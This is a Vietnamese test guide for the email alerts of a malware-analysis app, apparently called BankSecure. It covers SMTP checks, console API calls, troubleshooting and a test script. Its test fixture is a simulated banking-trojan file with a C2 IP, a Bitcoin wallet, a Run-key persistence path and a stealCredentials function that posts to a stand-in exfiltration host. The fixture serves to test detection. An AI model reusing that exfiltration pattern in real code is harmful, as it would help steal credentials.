# 🧪 TEST EMAIL FUNCTIONALITY

## HƯỚNG DẪN KIỂM TRA CHỨC NĂNG GỬI EMAIL

---

## ✅ CHECKLIST TRƯỚC KHI TEST

- [ ] Đã cấu hình SMTP trong `email_alerter.py`
- [ ] Đã có Gmail App Password (nếu dùng Gmail)
- [ ] User đã có email trong database
- [ ] Server đang chạy (`python server.py`)

---

## 📧 TEST 1: KIỂM TRA CẤU HÌNH EMAIL

### Bước 1: Đăng nhập

1. Truy cập: `http://localhost:8000`
2. Đăng nhập với tài khoản có email
   - Username: `admin`
   - Password: `admin123`

### Bước 2: Kiểm tra Email trong Session

Mở **Browser DevTools** (F12) → **Console**, chạy:

```javascript
fetch('/api/check-auth')
  .then(r => r.json())
  .then(data => {
    console.log('User Email:', data.email);
    if (!data.email) {
      console.error('❌ Email not found in session!');
    } else {
      console.log('✅ Email found:', data.email);
    }
  });
```

**Kết quả mong đợi:**
```
✅ Email found: your-email@gmail.com
```

---

### Bước 3: Kiểm tra Cấu hình SMTP (Admin Only)

**Console:**

```javascript
fetch('/api/email-config')
  .then(r => r.json())
  .then(data => {
    console.log('SMTP Config:', data.config);
    console.log('Demo Mode:', data.config.demo_mode);
  });
```

**Kết quả mong đợi:**
```json
{
  "smtp_server": "smtp.gmail.com",
  "smtp_port": 587,
  "sender_email": "your-email@gmail.com",
  "use_tls": true,
  "demo_mode": false,  // ← Phải là false để gửi email thật
  "alert_threshold": 70
}
```

⚠️ **Nếu `demo_mode: true`:**
- Email sẽ **KHÔNG** được gửi thật
- Chỉ ghi log vào console/file
- Cần cấu hình lại SMTP credentials

---

## 📧 TEST 2: GỬI TEST EMAIL

### Sử dụng API Test Email

**Console:**

```javascript
fetch('/api/test-email', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ email: 'your-email@gmail.com' })
})
  .then(r => r.json())
  .then(data => {
    if (data.success) {
      console.log('✅ Test email sent!');
      console.log('Demo Mode:', data.demo_mode);
    } else {
      console.error('❌ Failed:', data.error);
    }
  });
```

**Kết quả mong đợi:**
```json
{
  "success": true,
  "message": "Test email sent successfully to your-email@gmail.com",
  "demo_mode": false
}
```

### Kiểm tra Email Inbox

1. Mở email inbox của bạn
2. Tìm email từ: `your-email@gmail.com` (sender email)
3. Subject: `[BankSecure] ✅ SAFE - Analysis Report: test_email.txt`
4. Nội dung: HTML report với file info

**Nếu KHÔNG nhận được email:**
- Kiểm tra **Spam/Junk folder**
- Kiểm tra `demo_mode` có phải `false` không
- Xem log server để tìm lỗi

---

## 📧 TEST 3: PHÂN TÍCH FILE VÀ GỬI EMAIL TỰ ĐỘNG

### Bước 1: Tạo File Test Malware

Tạo file `test_malware.txt` với nội dung:

```text
// Simulated banking trojan patterns
const c2Server = "185.153.199.45";
const bankingServer = "banking-secure.tk";
const wallet = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";

function stealCredentials() {
    fetch("http://data-exfil.xyz/upload");
    captureKeystrokes();
}

// Registry persistence
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run

// Keylogger simulation
capturing keystrokes...
logging passwords...
```

### Bước 2: Upload và Phân Tích

1. Truy cập: `http://localhost:8000`
2. Chọn file `test_malware.txt`
3. Nhấn **Start Analysis**
4. Chờ phân tích hoàn tất (~10-15 giây)

### Bước 3: Kiểm tra Kết Quả

**Trên giao diện web:**

1. **Threat Level:** Nên hiển thị ~85-95% (HIGH/CRITICAL)
2. **Email Notifications Section:**
   - ✅ "Threat Alert Sent to your-email@gmail.com"
   - ✅ "PDF Report Sent to your-email@gmail.com"
3. **Floating Banner** (góc phải trên):
   - "Email Sent Successfully!"
   - ✅ Threat Alert sent
   - ✅ PDF Report sent

**Trong Server Log:**

```
[INFO] High threat detected (88), sending email alert to your-email@gmail.com...
[INFO] Generating PDF report...
[INFO] PDF report generated: reports/report_test_malware_20241204_143022.pdf
[INFO] Sending PDF report to your-email@gmail.com...
[INFO] ✓ PDF report sent to your-email@gmail.com
[INFO] Email sent successfully to ['your-email@gmail.com']
```

### Bước 4: Kiểm tra Email Inbox

Bạn sẽ nhận được **2 emails:**

#### Email 1: Threat Alert (⚠️)

**Subject:** `🚨 [CRITICAL] Malware Detected: test_malware.txt`

**Nội dung:**
- ⚠️ Critical Security Alert
- 📁 File Information (name, size, threat: 88/100)
- 🦠 VirusTotal Analysis
- ⚠️ Indicators of Compromise:
  - 🌐 1 suspicious IP: 185.153.199.45
  - 🌍 2 suspicious domains
  - 💰 1 Bitcoin wallet (RANSOMWARE INDICATOR)
  - 🔑 1 Registry persistence key
- 🔍 Detected Threats (top 5)
- 🛡️ Recommended Actions

#### Email 2: PDF Report (📄)

**Subject:** `[BankSecure] ⚠️ MALICIOUS - Analysis Report: test_malware.txt`

**Nội dung:**
- ⚠️ MALICIOUS FILE DETECTED!
- Threat Level: 88%
- 📁 File Information
- 🦠 VirusTotal Results
- 🔍 IOCs Found
- 💡 Recommendations

**Attachment:** `report_test_malware_20241204_143022.pdf` (~200KB)

---

## 📧 TEST 4: FILE AN TOÀN (KHÔNG GỬI CẢNH BÁO)

### Bước 1: Tạo File An Toàn

Tạo file `safe_file.txt` với nội dung:

```text
This is a safe file.
Hello World!
Testing analysis system.
No malicious content here.
```

### Bước 2: Upload và Phân Tích

1. Upload `safe_file.txt`
2. Nhấn **Start Analysis**

### Bước 3: Kiểm tra Kết Quả

**Trên web:**
- Threat Level: ~20-30% (LOW)
- Email Notifications:
  - "No Alerts Required - Threat level is low (25%)"
- **KHÔNG có Threat Alert email** (vì threat < 70%)
- **VẪN GỬI PDF Report email** (luôn gửi)

**Email nhận được: 1 email**

**Subject:** `[BankSecure] ✅ SAFE - Analysis Report: safe_file.txt`

**Attachment:** PDF report vẫn được gửi

---

## 🐛 TROUBLESHOOTING

### Lỗi 1: "No email address provided"

**Nguyên nhân:** User không có email trong database

**Giải pháp:**

```sql
-- Mở banksecure.db bằng DB Browser for SQLite
UPDATE users SET email = 'your-email@gmail.com' WHERE username = 'admin';
```

Hoặc:

```javascript
// DevTools Console
fetch('/api/user/update-email', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ email: 'your-email@gmail.com' })
})
  .then(r => r.json())
  .then(console.log);
```

---

### Lỗi 2: "SMTP Authentication failed"

**Nguyên nhân:**
- Email hoặc App Password sai
- Chưa bật 2-Step Verification

**Giải pháp:**
1. Kiểm tra `email_alerter.py` dòng 29-30
2. Tạo lại Gmail App Password
3. Xóa dấu cách trong App Password (16 ký tự liền)

---

### Lỗi 3: Demo Mode = true

**Nguyên nhân:** Password trong `email_alerter.py` vẫn là default

**Kiểm tra:**

```python
# email_alerter.py dòng 32
self.demo_mode = not sender_password or sender_password == "your_app_password"
```

**Giải pháp:** Thay `"your_app_password"` bằng App Password thật (16 ký tự)

---

### Lỗi 4: Email không vào Inbox (vào Spam)

**Nguyên nhân:** Gmail filter

**Giải pháp:**
1. Kiểm tra **Spam/Junk folder**
2. Đánh dấu "Not Spam"
3. Thêm sender vào Contacts
4. Tạo filter rule để không bị spam

---

### Lỗi 5: Connection timeout

**Nguyên nhân:** Firewall chặn port 587

**Giải pháp:**

```python
# Thử đổi sang port 465 (SSL)
# email_alerter.py
self.smtp_port = 465
# Và đổi trong __init__:
with smtplib.SMTP_SSL(self.smtp_server, self.smtp_port) as server:
    server.login(...)
```

---

## 📊 KẾT QUẢ MONG ĐỢI

### Test Malicious File:
- ✅ Threat level: 85-95%
- ✅ 2 emails nhận được (Alert + Report)
- ✅ PDF attached
- ✅ File auto-quarantined
- ✅ Banner hiển thị "Email Sent Successfully"
- ✅ Email status trong file info

### Test Safe File:
- ✅ Threat level: 20-30%
- ✅ 1 email nhận được (Report only)
- ✅ PDF attached
- ✅ No quarantine
- ✅ "No Alerts Required" message

---

## 🔧 SCRIPT TEST TỰ ĐỘNG

Tạo file `test_email.py`:

```python
#!/usr/bin/env python3
import requests
import time

BASE_URL = 'http://localhost:8000'

# 1. Login
login_resp = requests.post(f'{BASE_URL}/api/login', json={
    'username': 'admin',
    'password': 'admin123'
})
session = requests.Session()
session.cookies.update(login_resp.cookies)

print("✅ Logged in")

# 2. Check auth
auth_resp = session.get(f'{BASE_URL}/api/check-auth').json()
print(f"✅ User email: {auth_resp.get('email', 'N/A')}")

# 3. Check email config (admin only)
config_resp = session.get(f'{BASE_URL}/api/email-config').json()
print(f"✅ SMTP Server: {config_resp['config']['smtp_server']}")
print(f"✅ Demo Mode: {config_resp['config']['demo_mode']}")

# 4. Send test email
test_resp = session.post(f'{BASE_URL}/api/test-email', json={
    'email': auth_resp.get('email')
}).json()

if test_resp['success']:
    print(f"✅ Test email sent to {auth_resp.get('email')}")
else:
    print(f"❌ Test email failed: {test_resp.get('error')}")

# 5. Upload and analyze file
print("\n📤 Uploading test file...")
with open('test_malware.txt', 'rb') as f:
    files = {'file': ('test_malware.txt', f)}
    analysis_resp = session.post(f'{BASE_URL}/api/create-order', files=files).json()

if analysis_resp['success']:
    result = analysis_resp['analysis_result']
    print(f"✅ Analysis completed:")
    print(f"   Threat Level: {result['threat_level']}%")
    print(f"   Email Alert Sent: {result.get('email_alert_sent', False)}")
    print(f"   PDF Sent to Email: {result.get('pdf_sent_to_email', False)}")
else:
    print(f"❌ Analysis failed: {analysis_resp.get('error')}")

print("\n✅ All tests completed! Check your email inbox.")
```

Chạy:

```bash
python test_email.py
```

---

## ✅ HOÀN TẤT TEST

Nếu tất cả tests đều pass:
- ✅ Email configuration hoạt động
- ✅ Threat alerts được gửi tự động
- ✅ PDF reports được gửi tự động
- ✅ UI hiển thị email status
- ✅ Hệ thống sẵn sàng sử dụng!

**Chúc mừng! Hệ thống email đã hoạt động hoàn hảo! 🎉**

---

## 📚 TÀI LIỆU THAM KHẢO

- [EMAIL_CONFIG.md](EMAIL_CONFIG.md) - Hướng dẫn cấu hình chi tiết
- [HUONG_DAN_SU_DUNG_EMAIL.md](HUONG_DAN_SU_DUNG_EMAIL.md) - Hướng dẫn sử dụng
- `email_alerter.py` - Source code email module
- `server.py` (dòng 950-1030) - Logic gửi email tự động

